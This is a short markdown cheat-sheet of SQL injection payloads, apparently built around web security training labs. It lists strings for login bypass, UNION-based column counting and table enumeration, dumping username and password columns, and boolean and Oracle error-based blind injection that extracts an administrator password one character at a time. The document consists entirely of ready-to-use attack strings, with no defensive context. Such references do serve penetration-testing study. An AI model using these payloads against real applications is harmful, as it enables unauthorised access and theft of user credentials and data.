# SQL Injection Master Payloads Cheat-Sheet

## 1. Basic & Auth Bypass
- **Retrieve Hidden Data:** `' OR 1=1--`
- **Admin Login Bypass:** `administrator'--`

## 2. UNION Attack Setup
- **Count Columns (ORDER BY):** `' ORDER BY 1--` *(increment until error)*
- **Confirm Columns (NULL):** `' UNION SELECT NULL,NULL--`
- **Find Text Column:** `' UNION SELECT 'a',NULL--`

## 3. Database Version
- **MySQL / MSSQL:** `' UNION SELECT @@version,NULL%23`
- **Oracle:** `' UNION SELECT banner,NULL FROM v$version--`
- **PostgreSQL:** `' UNION SELECT version(),NULL--`

## 4. Database Enumeration (Non-Oracle)
- **List Tables:** `' UNION SELECT table_name, NULL FROM information_schema.tables--`
- **List Columns:** `' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='users_xxxxxx'--`
- **Dump Data (2 Cols):** `' UNION SELECT username_col, password_col FROM users_xxxxxx--`
- **Dump Data (1 Col):** `' UNION SELECT NULL, username||'~'||password FROM users--`
## 5. Blind SQL Injection (Boolean / Conditional Responses)
- **Verify True vs False:**
  - True: `TrackingId=xyz' AND '1'='1--`
  - False: `TrackingId=xyz' AND '1'='2--`
- **Check Password Length:** `' AND LENGTH((SELECT password FROM users WHERE username='administrator')) = 20--`
- **Extract Password (PostgreSQL/MySQL):** `' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'),1,1)='a`

## 6. Blind SQL Injection (Conditional Errors - Oracle)
- **Verify True (500 Error) vs False (200 OK):**
  - True: `' AND (SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual)='a`
  - False: `' AND (SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual)='a`
- **Extract Password (Oracle):** `' AND (SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE 'a' END FROM users WHERE username='administrator' AND SUBSTR(password,1,1)='a')='a`
## 7. Visible Error-Based SQL Injection
- **Leak Data via Type Conversion (`CAST`):** `' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--`
